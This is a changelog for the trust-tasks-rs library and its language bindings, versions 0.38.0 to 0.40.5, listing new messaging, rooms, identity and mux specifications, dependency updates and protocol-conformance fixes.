## [0.40.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.4...trust-tasks-rs-v0.40.5) — 2026-11-19


### Specifications

- **vtc/rooms/community**: A community-owned room states and changes its signal delay (create 0.5, update 0.4, get 0.5) ([#1336](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1336))

A room a member owns states its signal delay at rooms/create 0.3 and its
  administrators change it at the host with rooms/signal-delay/set 0.1. A
  room the community owns could do neither: the community is both the
  holder of `admin` and the host, and vtc/rooms/community/create and
  update carried no such member, so every community room waited a
  randomised few seconds before each rooms/changed signal however its
  members used it.

  - create 0.5 takes an optional `signalDelay` (absent = randomised),
    records it in the room's host record and always echoes it. A `none`
    create is audited with the create.
  - update 0.4 takes an optional `signalDelay`, applied to the host record
    with the other details, together or not at all; a change of the delay
    alone is a change (audited, details timestamps move) that needs no
    profile write. It touches no watch.
  - get 0.5 always serves the room's `signalDelay`.
  - Both writes refuse `signalDelayNotPermitted` when the community's
    governance as host keeps the delay everywhere, applying nothing.
  - A surface offering `none` SHOULD say what it gives up.

  Links to create 0.4, update 0.3 and get 0.4 move to the new versions.



## [0.40.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.3...trust-tasks-rs-v0.40.4) — 2026-11-17


### Added

- **vta/dids**: List, get and methods for every identity a VTA holds; method-neutral context deletion ([#1332](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1332))

A VTA holds identities of several methods, and the only way to ask which
  was once per method: vta/webvh/dids/list, vta/webs/dids/list. Every client
  asked only the methods it knew about, so a VTA whose identities were all
  did:webs reported none, and a new method would add a question to every
  client.

  - vta/dids/_shared/0.2: CONVENTIONS §20 (every identity: which are
    summarised, who sees what, the summary, methods), DidSummary and
    MethodInfo, a did:key profile, and a Summary details heading in each
    profile. §3.1's level-1 refusal is scoped to the key-role tasks.
  - vta/dids/list/0.1, get/0.1, methods/list/0.1.
  - vta/contexts/update-did/1.2: the DID must be one the VTA holds in that
    context (notHeld), and its class may be the context's (didClassConflict).
  - vta/contexts/delete/1.2: every DID in the subtree is deleted as its
    method's delete task deletes it, host work settled first. 1.1 named
    did:webvh only, so a did:webs record was removed while its key event log
    stayed published as a live identity.
  - vta/contexts/preview-delete/2.0: `dids` (every method) replaces
    `webvhDids`, which left did:webs out of the confirmation.
  - vta/webvh/dids/list/1.0 and vta/webs/dids/list/0.1 retired in favour of
    vta/dids/list/0.1.

  Bindings regenerated for all four languages.

- **vtc/storage/credentials/recipient**: Add vtc/storage/credentials/recipient/0.1 ([#1329](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1329))

A room-hosting administrator's client asks the community for the key a
  vtc/storage/credentials/set sealed block is sealed to: the Ed25519 key it
  opens with, as its did:key, and the verification method in its DID
  document that publishes it.

  A client that cannot resolve and verify the community's DID could not
  seal at all. A browser console reading a did:webs would need KERI
  verification, and a hosted did:webvh would need a log from another
  origin. The VTC console read only the same-origin did.jsonl, which a
  did:webs community never serves. The answer comes over the same
  authenticated channel the credential then goes over, and is the same
  for every DID method. `notPublished` covers a key the community's
  document no longer lists, so nothing is sealed past a rotation.

  credentials/set 0.3's sealed-block definition and `related` now point
  at it (prose only).



## [0.40.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.2...trust-tasks-rs-v0.40.3) — 2026-11-17


### Added

- **vtc/community/logo**: Add vtc/community/logo/update/0.1 and vtc/community/logo/show/0.1 ([#1324](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1324))

* feat(vtc/community/logo): add vtc/community/logo/update/0.1

  An administrator hands the community a new logo, which the community
  re-encodes, strips of metadata and stores in place of the one it holds;
  `image: null` removes it. The answer is the stored re-encoding's digest,
  media type, size and dimensions.



## [0.40.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.1...trust-tasks-rs-v0.40.2) — 2026-11-16


## [0.40.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.0...trust-tasks-rs-v0.40.1) — 2026-11-16


## [0.40.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.39.0...trust-tasks-rs-v0.40.0) — 2026-11-14


### Added

- **messaging**: Wake a device through its own mediator, and end-to-end delivery receipts ([#1297](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1297))

Two gaps in getting a document to a device that is on another mediator
  or has no agent of its own.

  Waking (messaging/wake/set 0.1, messaging/wake/request 0.1):
  - messaging/wake/set: an account gives its own mediator the opaque
    WakeHandle its push gateway issued, or clears it (absent = clear). The
    mediator never holds a token. Response { wakeCapable }.
  - messaging/wake/request: a sender that has just queued mail for a DID
    asks that DID's mediator to ring, naming the queued messages by their
    stored ids (<= 8). Contentless. The mediator rings (push/wake, as
    itself) only when the account has a handle, every id is queued for it,
    fresh (10 min) and undelivered, the stored sender is the requester
    where the envelope reveals one, the requester is not blocked, the
    account is offline, no id has rung before, and per-(sender, addressee)
    and per-addressee limits hold. Requests may arm for 120 s. The response
    is always {} so it is not a presence oracle. Proof REQUIRED.
  - push/register 0.3: `selfControl` lets a device with no controller VTA
    register as its own controller, with an initial allowlist (normally its
    mediator), under gateway policy (push/register:selfControlRefused).
    Exactly one of controllerVtaDid / selfControl.
  - push binding 0.1 (draft, in place): §3.5 sender-requested,
    mediator-triggered wake; self-controlled handles in §3.3.

  Receipts (messaging/receipt 0.1, TSP binding 0.2):
  - messaging/receipt: a fire-and-forget Trust Task { confirms } the
    recipient's delivery layer sends to the transport-authenticated sender
    once it durably holds a message that asked for a receipt. Requested,
    never automatic; may be declined; settles only from the addressed
    party; never answered. A transition section accepts the earlier
    https://affinidi.com/delivery/1.0/receipt body alongside it.
  - TSP binding 0.2: optional `deliveryId` envelope member requests a
    receipt; envelope type unchanged, so 0.1 and 0.2 interoperate.
  - DIDComm binding 0.2 (draft, in place): §2.1, a `delivery_id` header
    requests a receipt (not `thid`, which §3.1 gives to threadId).

  Regenerates the Rust, TypeScript, Go and Dart bindings.

- **rooms**: Load-older paging by version (records/list 0.8, keys/browse 0.6) and host size limits in rooms/info 0.5 ([#1289](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1289))

rooms/records/list 0.8 adds `beforeVersion`, an exclusive upper bound on
  `version` that mirrors `sinceVersion`. Under `newestFirst` (0.7) it lets a
  reader showing a conversation from its head ask for the records before the
  oldest one it holds by naming that version, with no cursor to keep: the
  cursor is the host's, short-lived and lost with the client's state. It
  applies under either order, and a cursor now belongs to the bounds as well
  as the order it was issued under. Not `extends: "0.7"`: a 0.7 host that
  pruned the bound would answer "load older" with the room's head.

  rooms/keys/browse 0.6 passes `beforeVersion` through for a member whose
  surface reaches the room only through their key holder, and answers
  `hostRefused` rather than drop the bound against a host without
  records/list 0.8.

  rooms/info 0.5 (`extends: "0.4"`) adds two optional response members so a
  client can refuse before it writes: `maxRecordDocumentBytes`, the largest
  rooms/records/put document the host accepts (its own per-record limit,
  refused with `recordTooLarge`, never above put 0.6's declared 2 MiB), and
  `maxChunkSize`, the largest proxied chunk it admits at its own size. File
  limits and the member's allowance were already in the response (`limits`,
  `usage.member.limits`).

  Requested by a wallet integrator (OpenVTC/verifiable-trust-infrastructure#2294,
  points 3 and 4). `order` itself shipped in records/list 0.7 / keys/browse
  0.5 ([#1088](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1088)) and put's `maxDocumentBytes` in records/put 0.6 ([#1252](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1252)).

- **chat/direct**: A message from one person to another, rewritable by its author (chat/direct/message/0.1) ([#1066](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1066))

* feat(chat/direct): a message from one person to another, rewritable by its author (chat/direct/message/0.1)



### Build & CI

- **https**: Jsonwebtoken 11 in trust-tasks-https, jsonschema 0.60 in trust-tasks-rs ([#1290](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1290))

Aligns the two dependencies a downstream workspace (OpenVTC VTI) compiles
  twice because these crates pinned older majors: jsonschema 0.49 in
  trust-tasks-rs (`validate` feature) beside its 0.60, and jsonwebtoken 10 in
  trust-tasks-https (`jwt` feature) beside its 11.

  jsonschema is private to trust-tasks-rs (no jsonschema type is in its public
  API) and needed no code change. jsonwebtoken is public through
  `JwtBearerAuth::new(DecodingKey, Validation, _)`, so a consumer that builds
  those values with jsonwebtoken 10 must move to 11: a break of the `jwt`
  feature's API, hence the `!`. No source change was needed in this crate.



### Fixed

- **rs,https,ts,go,dart**: Refuse a document that marks an unrecognized ext namespace critical ([#1256](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1256))

* fix(rs,https,ts,go,dart)!: refuse a document that marks an unrecognized ext namespace critical

  SPEC §4.5.2 rule 4: a consumer that does not recognize a namespace named in
  extCritical MUST NOT process the document and MUST reject it with
  unsupportedExtension. No runtime read the member, so a document whose payload
  type does not model it was processed as if the namespace were absent.

  Each runtime gains a check (check_critical_extensions, checkCriticalExtensions,
  CheckCriticalExtensions) that walks the payload as received alongside its
  schema, applies rules 1, 2 and 4, and runs in every consume pipeline after
  the proof and per-specification checks and before the item-11 record. The
  recognized namespaces are a new consume-checks option, empty by default.
  Shared vectors in fixtures/consume/ext-critical.json pin the four together.

- **chat/direct**: Describe the oneOf members of message/0.1 and regenerate its bindings ([#1295](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1295))

* fix(chat/direct): describe the oneOf members of message/0.1 and regenerate its bindings

  #1066 merged with five undescribed payload members, which the description
  ratchet refuses, and with TypeScript, Go and Dart bindings generated before
  the front matter's maxDocumentBytes. Describe the members and regenerate.



## [0.39.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.38.0...trust-tasks-rs-v0.39.0) — 2026-11-13


### Added

- **messaging/queue/purge**: 0.1 gains storedBefore and selectedAt to pin a confirming purge to its dry run ([#1288](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1288))
- **rooms/records/put**: 0.6 declares a 2 MiB document bound ([#1252](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1252))

* feat(rooms/records/put): 0.6 declares a 64 KiB document bound

  rooms/records/put/0.6 extends 0.5 and changes no member. Its front matter
  declares maxDocumentBytes.request: 65536, the bound a deployed host already
  enforces, so hosts stop disagreeing on the largest record and a room can move
  between them without stranding records; larger content goes through files.
  Adding the bound to 0.5 in place would have narrowed what a 0.5 host must
  accept. The response declares no bound.

  Rust, TypeScript, Go and Dart regenerated; earlier versions now carry
  "superseded by rooms/records/put/0.6".

- **rs,build**: A generated file names the runtime contract it needs ([#1253](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1253))

trust-tasks-rs gains a hidden __private::ABI_V1, and every file
  trust-tasks-build generates for an application opens with
  const _: () = ::trust_tasks_rs::__private::ABI_V1; under a comment naming
  the trust-tasks-build version. A runtime too old for the generator, or one
  that has moved to a newer contract, now fails on that line with an error
  naming the contract, instead of on whichever hidden door the generated code
  reaches first ([#1101](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1101)). The in-repo prebuilt tree is unchanged.

- **rs,https**: Build the HTTPS server on consume_dispatched; async handlers and auth ([#1244](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1244))

* feat(rs,https)!: build the HTTPS server on consume_dispatched; async handlers and auth

  HttpsServer now runs every framework check through
  trust_tasks_rs::consume_dispatched_answer and keeps only the HTTP steps.
  The checks only it had become ConsumeChecks options (require_attribution,
  proof_did_methods, received_bytes). Adds on_async/on_ack_async, an
  AsyncAuth trait every Auth satisfies, extends forward routing with
  unsupportedVersion, and per-type maxDocumentBytes enforcement with a body
  limit derived from the registered tasks.

- **rs,build,ts,ts-gen,go,dart**: Emit only the $defs each schema constant reaches ([#1243](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1243))

* feat(rs,build,ts,ts-gen,go,dart): emit only the $defs each schema constant reaches

  Each generated request and response schema constant now keeps only the root $defs its root reaches: the request drops Response and what only the response uses, the response document drops what only the request uses. Registry bundles are unchanged, so no pinned digest moves. Types are still generated from the whole schema.

  trust-tasks-rs packages at 10,037,990 bytes (9.57 MiB) against 10,349,753 (9.87 MiB) before.

- **rs,tsp,didcomm,didcomm-v1**: One guarded consumer for the binding crates; answer an authenticated unparsable body ([#1241](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1241))

The TSP, DIDComm v2.1 and DIDComm v1 consumers each carried the same wrapper
  (record, freshness policy, consume/consume_dispatched). It now lives once in
  trust-tasks-rs as GuardedConsumer; each binding consumer dereferences to it and
  keeps only its unpack and its envelope check (the DIDComm thread headers).

  receive now answers an authenticated body that fails to deserialise, or fails
  the thread cross-check, with ConsumeOutcome::Rejected(malformedRequest),
  addressed to the transport-authenticated sender and refused before the item-11
  record is written, as binding section 4 requires and the Go and Dart bindings
  already do. It used to return Err with nothing to answer.

- **rs**: No prebuilt specification families by default ([#1240](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1240))

`trust-tasks-rs` and the `trust-tasks` facade now have `default = []`. A
  plain dependency compiles the runtime and the framework's own
  `trust-task-*` modules, not every deprecated prebuilt family (a ~17 GB
  build). A consumer that still uses `specs::<family>` enables
  `features = ["all-specs"]`, or the one family it uses.

- **messaging/mux**: Admin-list, admin-revoke and admin-revoke-all for operators ([#1234](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1234))

Adds three administrator tasks (0.1, draft) for DID multiplexing, the
  operator side of the mediator design's §7.8:

  - messaging/mux/admin-list: list stored grants by principal DID, member
    DID or both (one is required), paged, in every state, without the
    signed statements; with `member`, the member's current epoch.
  - messaging/mux/admin-revoke: revoke grants of other accounts by
    principal, member, both, or member + grantIds; a bounded batch per
    request (`limit`), with an exact `remaining` count; synchronous detach,
    replay floors raised, detached events and grantsRevoked notices with
    reason `admin`.
  - messaging/mux/admin-revoke-all: advance a member DID's epoch without
    its signature, naming the current epoch so a replay is inert; same
    state change as revoke-all, reported with reason `admin`.

  admin-list admits the admin, rootAdmin and mediator account types, as
  messaging/mux/connections does. The two destructive tasks admit admin and
  rootAdmin only, and refuse an admin whose target member or principal is a
  rootAdmin account with <slug>:protectedAccount, as messaging/account/remove
  protects root admins. No shared-schema change: DetachReason,
  MemberChangeReason and the grantsRevoked notice already carry `admin`.
  Regenerates the Rust, TypeScript, Go and Dart bindings.

- **messaging/monitor**: Opt-in mux membership events (event 0.3, subscribe 0.2) ([#1235](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1235))

messaging/monitor/subscribe 0.2 (extends 0.1) adds `membership`, a
  MembershipFilter whose presence opts a subscription in to mux membership
  events (none are sent without it), and `traffic: false` for a
  membership-only tap. Non-admins are narrowed to changes they are party
  to, as for traffic.

  messaging/monitor/event 0.3 (extends 0.2) adds `membership`, an array of
  MonitorMembershipEvent (occurredAt, change attached|detached, principal,
  member, wire didcomm|tsp, source grant|attach, reason, optional
  sessionId) mirroring each messaging/mux/event member change, and
  `membershipDropped`. MonitorEvent and the closed TrafficStage are
  unchanged: a membership change is not a step in a message's life.

  Shared, additive in place: MembershipChange, MonitorMembershipEvent and
  MembershipFilter in messaging/_shared/0.3/mediator-ops; MuxWire in
  messaging/mux/_shared/0.1. Regenerates the Rust, TypeScript, Go and Dart
  bindings.



### Build & CI

- Catch superseded versions and drifted counts in the docs ([#1268](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1268))

The stale-references check now reads every *.md outside specs/ (READMEs,
  guides, docs/, the latest version of each binding) and every
  examples/**/trust-tasks.toml [tasks] pin, as well as the registry. A
  reference may be a link, a mention, a path through a mirroring directory
  (specs/…, src/…), a generated module path (acl::grant::v0_2,
  acl/grant/v0_2) or a Type URI. CHANGELOGs, SPEC.md and ADRs are history;
  other deliberate references are listed with a reason under `documents` in
  stale-references-allowlist.json. `npm run fix-stale-references` rewrites the
  text references in documents too.

  Fixed what it found: README examples in trust-tasks-rs, -https and -proof
  on acl/grant 0.1; the push binding's links to push/* and device/set-wake
  0.1; CONTRIBUTING-SPECS.md's examples; consumer-side-generation.md, which
  said examples/consumer-app pins acl/grant/0.2 and keys/list/0.2 (it pins
  0.3 and `latest`).

  New scripts/check-doc-facts.mjs (`npm run check-doc-facts`, in `npm run
  check` and a `documented facts match the tree` job in checks.yml) checks
  the facts the docs still state in prose: RELEASING.md's package table
  against the manifests and release-pr.sh's lists, the crates DEVELOPMENT.md
  says do not depend on trust-tasks-rs, the layout table, the Node floors,
  and the current framework version.



### Fixed

- **rs,ts,ts-tsp,proof,didcomm,didcomm-v1,tsp,dart-didcomm,dart-tsp,go-didcomm,go-tsp**: Message bindings enforce document size bounds; shared extends routing vector ([#1263](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1263))

Size bounds ([#1121](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1121)). GuardedConsumer::consume_body and
  consume_body_dispatched, the inbound half of the DIDComm, DIDComm v1 and
  TSP consumers, now hold a body to its specification's declared
  maxDocumentBytes (SPEC §12.4) and refuse a larger one malformedRequest. The
  refusal comes after the envelope has authenticated the sender, goes to that
  sender, and is made before the item-11 record is written. The size is the
  body's compact JSON text, because those stacks hand over a decoded body. A
  specification that declares no bound gets no default bound.
  consume_inbound and consume_dispatched used to hold a document read forward
  along extends to the implemented version's bound. They no longer do, because
  a later version may declare a larger bound. The Dart DIDComm and TSP
  consumers and the TypeScript TSP consumer now apply the same rule. The
  TypeScript consumer reads SPEC.maxDocumentBytes defensively, since core
  0.29.0 does not carry it yet.

  Extends ([#1117](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1117)). trust-tasks-go/didcomm and trust-tasks-go/tsp now require
  the published core v0.11.0, use ReadForSpecWith, and take an optional
  Consumer.Extends lookup that is passed through to ConsumeOptions.Extends.
  They already pass the received bytes as ConsumeOptions.Received, so size
  bounds take effect there once they require a core that carries #1251's
  check, which v0.11.0 predates.
  A new shared vector, fixtures/consume/extends-routing.json, is run by all
  four runtimes. It found that TypeScript's readForSpec refused the
  implemented version's own #request Type URI as unsupportedType; that is now
  fixed.

  Proof ([#1092](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1092)). verify_raw no longer clones the whole document (or the
  proof) to drop `proof`. It serialises a borrowed view without that member.
  The byte-for-byte fixtures still pass.

- **rs,ts,go,dart,go-didcomm,go-tsp,ts-tsp**: Settle the open runtime parity rows ([#1251](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1251))

* fix(rs,ts,go,dart): settle the open runtime parity rows

  Replay guard: a capacity below one takes the default capacity in all four
  libraries. Rust's InMemoryReplayGuard::new(0) no longer panics and the
  TypeScript constructor no longer throws RangeError; Go and Dart already
  defaulted. Moving the two to the default only relaxes them.

- **rs,https,dart-https**: Run the attribution gate before the route lookup ([#1246](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1246))

Both HTTPS servers looked the route up before the attribution gate, so a sender with neither a bearer token nor a proof could tell a registered type (proofRequired) from an unregistered one (unsupportedType).

  The Rust server now runs on consume_dispatched_answer, so the reorder is made there: the checks that read only the envelope (expiry, recipient, freshness, identity) and the attribution gate move out of consume_core into envelope_checks, which consume_inbound and consume_dispatched_answer both run ahead of their item-3 type check. The route lookup still precedes the DID-method screen and proof verification, so an unregistered type never reaches a resolver.

  The Dart server runs the same checks before the route lookup and before decoding the payload.

- **rs,ts,go,dart**: Issue an error response as the consumer, not as the rejected document's recipient ([#1249](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1249))

SPEC §8.1 makes an error response's issuer the consumer that emitted it. All four runtimes copied the rejected document's in-band recipient into it, which is unchecked for a refusal raised before item 5 and, under wrongRecipient, is by definition another party. The transport-level reject now sets the issuer to the transport's own identity where it has one; with none, it keeps the in-band recipient except under wrongRecipient, where it leaves the issuer out.



### Performance

- **rs,https**: Hash, compare and route each inbound document once ([#1259](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1259))

* test(rs,https): time the inbound path and pin the item-11 digest values



## [0.38.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.37.15...trust-tasks-rs-v0.38.0) — 2026-11-12


### Added

- **messaging/mux/ack**: Acknowledge frames on the mux connection they were delivered on (0.1) ([#1174](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1174))

* feat(messaging/mux/ack): acknowledge frames on the mux connection they were delivered on (0.1)

- **vta/dids**: Key assurance levels — create/1.1 and upgrade/1.0, recovery only at level 3, threshold custodians ([#993](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/993))

* feat(vta/dids): key assurance levels — create/1.1 and upgrade/1.0, recovery only at level 3, threshold custodians

  Key roles were all-or-nothing: every key-role identity needed an external
  recovery key, and an identity without roles was not served at all. The VTI
  specification now gives every service DID a key assurance level its operator
  chooses (VTI-KEY-194): 1 single key, 2 role-separated, 3 recoverable.

  - vta/dids/create/1.1: `assuranceLevel` (2 or 3) is required;
    `recoveryCommitment` is required at level 3 and refused at level 2; a level-3
    identity under a method with witnesses needs one (witnessRequired); a
    template MAY set a level floor (assuranceLevelBelowTemplate). create/1.0 is
    released, so the changed shape is a new version rather than an in-place edit.
  - vta/dids/upgrade/1.0 (new): raise an identity's level in place, from 1 to
    2 or 3 or from 2 to 3, with fresh keys for every tightened role; never lower.
    `previousKeys` is retire (RECOMMENDED), revoke, or, from level 1, keep.
  - _shared/0.1 (additive): KeyAssuranceLevel, RecoveryCustodian and its kind,
    ThresholdRecoveryCommitment (a condition over whole keys, VTI-KEY-210–221),
    the declareAssuranceLevel change, the roleKeysInBackups warning; CONVENTIONS
    §3.4 (levels and the `keyAssurance` member), §3.5 (raising), §5.6–§5.7
    (recovery custodians, threshold custodians), §19, two family error codes
    (assuranceLevelMismatch, witnessRequired), and level-scoped custody, witness
    and approval rules.
  - 1.0 tasks, additively: keys/rotate gains `useRecoveryKey` and
    `recoveryProof`; keys/list reports `assuranceLevel`; keys/revoke
    `scope: boundary` and recover are level 3 only; update refuses
    `keyAssurance` and the removal of a level-3 identity's last witness.
  - Method profiles: did:webvh names the recovery commitment in
    `state.keyAssurance`; did:webs maps the levels onto its next-key threshold,
    every rotation exposes K and commits a fresh K′.
  - vta/webs/dids/create/0.2 now links vta/dids/create/1.1.

  Rebased onto main as one commit (was five, including a merge of main).
  Bindings regenerated (Rust, TS, Go, Dart).

- **vta/webs/dids/create**: DID classes, service DIDs and DID templates (0.2) ([#1159](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1159))

create 0.2 takes a required didClass (relationship, persona or service,
  VTI-KEY-190 - 193) and records it. A service did:webs - the durable identity
  of the VTA, a VTC, a VTN, a host service or an integration - is allowed at
  level 1 as an optional, alpha method (VTI-KEY-001 / VTI-KEY-003 as being
  amended, dtgwg-vti-spec#120), enabled separately in the VTA's configuration
  (serviceDidNotPermitted when it is off); didClassConflict holds VTI-KEY-193.

  A DID may be shaped by a DID template (template, templateContext,
  templateVars), exclusive of the explicit service and alias members. The VTA
  renders it and maps its document onto the did:webs derivation: one Ed25519
  signing key in authentication and assertionMethod, one designated X25519 key
  agreement key, designated services and aliases; anything else is refused
  with templateNotRepresentable (details.reason, details.members), and
  templateNotFound / templateVarsInvalid as for the other template consumers.

  Family conventions move to vta/webs/_shared/0.2 (CONVENTIONS.md section 1
  rewritten for classes and service DIDs, section 9 the template mapping;
  webs-records adds WebsDidClass and an optional didClass on the record).
  0.1 is unchanged and now superseded.

  Bindings regenerated for Rust, TS, Go and Dart.

- **rooms/watch**: A live watch for an open conversation (0.2), and rooms/keys/watch 0.2 ([#1087](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1087))

* feat(rooms/signal-delay/set): a room may turn off the watch signal's randomised delay (0.1), served by rooms/info 0.4

  A host waits a randomised few seconds before sending a rooms/changed
  signal (producer item 4), so that a signal's time does not mark one
  write. In a room used as a conversation that is a few seconds between
  one member writing and another seeing it, on every message.

  rooms/signal-delay/set/0.1 lets a holder of `admin` set the room's
  signal delay to `randomised` (the default) or `none`. It is the room's
  setting, not a watcher's: an undelayed signal lets a party who sees both
  the write reach the host and the signal leave it match the two, which
  gives away every writer, so one watcher cannot opt out for itself. The
  request carries a reason and a proof; the host audits each change and
  may refuse a setting its governance will not apply
  (`signalDelayNotPermitted`). A room can choose only whether there is a
  delay, never its interval.

  rooms/info/0.4 serves `signalDelay` to every member, always present.
  rooms/changed/0.1 producer item 4 applies the setting the host serves
  and never a watcher's preference, and its Correlation section says what
  `none` gives up. `SignalDelay` is a new definition in
  rooms/_shared/0.2. Links to rooms/info/0.3 move to 0.4.

- **rooms/signal-delay/set**: A room may turn off the watch signal's randomised delay (0.1), set at rooms/create 0.3 and served by rooms/info 0.4 ([#1084](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1084))

* feat(rooms/signal-delay/set): a room may turn off the watch signal's randomised delay (0.1), served by rooms/info 0.4

  A host waits a randomised few seconds before sending a rooms/changed
  signal (producer item 4), so that a signal's time does not mark one
  write. In a room used as a conversation that is a few seconds between
  one member writing and another seeing it, on every message.

  rooms/signal-delay/set/0.1 lets a holder of `admin` set the room's
  signal delay to `randomised` (the default) or `none`. It is the room's
  setting, not a watcher's: an undelayed signal lets a party who sees both
  the write reach the host and the signal leave it match the two, which
  gives away every writer, so one watcher cannot opt out for itself. The
  request carries a reason and a proof; the host audits each change and
  may refuse a setting its governance will not apply
  (`signalDelayNotPermitted`). A room can choose only whether there is a
  delay, never its interval.

  rooms/info/0.4 serves `signalDelay` to every member, always present.
  rooms/changed/0.1 producer item 4 applies the setting the host serves
  and never a watcher's preference, and its Correlation section says what
  `none` gives up. `SignalDelay` is a new definition in
  rooms/_shared/0.2. Links to rooms/info/0.3 move to 0.4.

- **rooms/records/list**: Newest-first listing for a conversation's head (0.7), and rooms/keys/browse 0.5 ([#1088](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1088))

Chat clients open a conversation at its newest messages, but a room
  listing only paged forward from sinceVersion, so a client opening a room
  with tens of thousands of records had to page from the start.

  rooms/records/list 0.7 adds an optional `order` (`oldestFirst`, the
  default, or `newestFirst`), defined once as `ListOrder` in
  rooms/_shared/0.2. Newest first returns rows in descending version;
  sinceVersion still bounds from below; tombstones and lastPrune are
  unchanged; a cursor is valid only under the order it was issued for
  (invalidCursor otherwise). The spec states what makes it correct for chat
  although edits move a record's version: a newest-first listing whose
  lowest version is V holds every record whose current version is above V,
  so every message created since V; a reader orders by createdAt, not by
  row order. A record changed mid-listing moves above the listing's first
  row, so a catching-up reader takes the first page's highest version as
  its watermark, and only after reading to the end.

  rooms/keys/browse 0.5 passes `order` through, and adds `maxPages`,
  `cursor` and response `nextCursor`: a 0.4 recipient always reads the
  host's listing to its end, so order alone would still read the whole
  room before answering. The MemberProfile "Near the room's head" rule
  now says how a newest-first reader finds names (500 rows below the
  earliest record it shows reach at least 500 versions).

- **rooms/keys/read-marker**: A member's read marker kept by their key holder, so every device agrees on unread (0.1), and rooms/keys/list 0.3 ([#1086](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1086))

rooms/changed 0.1 counts unread messages against a read marker that was each
  client's own, so a member's phone and laptop disagreed about what is unread and
  a notification read on one device stayed on the other.

  - rooms/keys/read-marker/set 0.1: a member's client tells their key holder
    where the member has seen a room up to (room version + host createdAt of the
    newest message seen). The marker only moves forward (greater version; at equal
    version, later createdAt) unless `rewind: true` ("mark as unread"); the answer
    is the marker in force and `moved`, so racing devices converge without a
    precondition. Acting as the member, delegates refused, notHeld as for
    rooms/keys/label. Idempotent; retry class two.
  - rooms/keys/read-marker/moved 0.1: one-way, key holder to the member's other
    clients holding a rooms/keys/watch on the room as that member (never the
    setter), so a device can clear a notification.
  - rooms/keys/list 0.3: each entry may carry `readMarker`, returned under
    includePersonal beside the personal label.
  - ReadMarker in rooms/_shared/0.1/read-marker.schema.json.
  - rooms/changed 0.1 (draft, prose): a reader MAY keep its marker with its key
    holder; it is still never sent to the host, the room or another member.

- **messaging/mux**: Connections, an administrator's view of live mux connections ([#1083](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1083))

Adds messaging/mux/connections/0.1: an administrator lists a mediator's live mux connections — principal, wire (didcomm | tsp), openedAt, exact memberCount, and members with source, grantId, scope, expiresAt and deliveryActive — paged by cursor/limit with a per-page member budget that splits a large connection across pages, and a required coverage (allInstances | thisInstance) so a horizontally scaled mediator never implies completeness it lacks. Regenerates the Rust, TypeScript, Go and Dart bindings.



### Build & CI

- Guard version edits, release lists, crate size and released spec policy; one-pass registry dates ([#1213](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1213))

* ci: guard version edits, release lists, crate size and released spec policy; one-pass registry dates

  Pipeline fixes from the 2026-11-11 repository review.

  - Crate size ([#1097](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1097)): the `package` job fails when the trust-tasks-rs .crate
    exceeds 9.9 MiB and warns above 9.5 MiB; CHANGELOG.md is excluded from the
    package. Measured here at 10,308,682 bytes (9.83 MiB) after the exclusion.
  - deploy.yml ([#1133](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1133)): the deploy job joins one `deploy-production`
    concurrency group (never cancelled) and skips a queued deploy whose commit
    main has moved past, so an older run cannot roll the site back.
  - check-published-schemas ([#1134](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1134)): front matter parsed as YAML; the full
    derived per-variant policy (proof and issuedAt request/response,
    parties[].requirement, bearer) is compared; a deleted or renamed released
    file fails. Regression fixtures and tests in scripts/test-checks/.
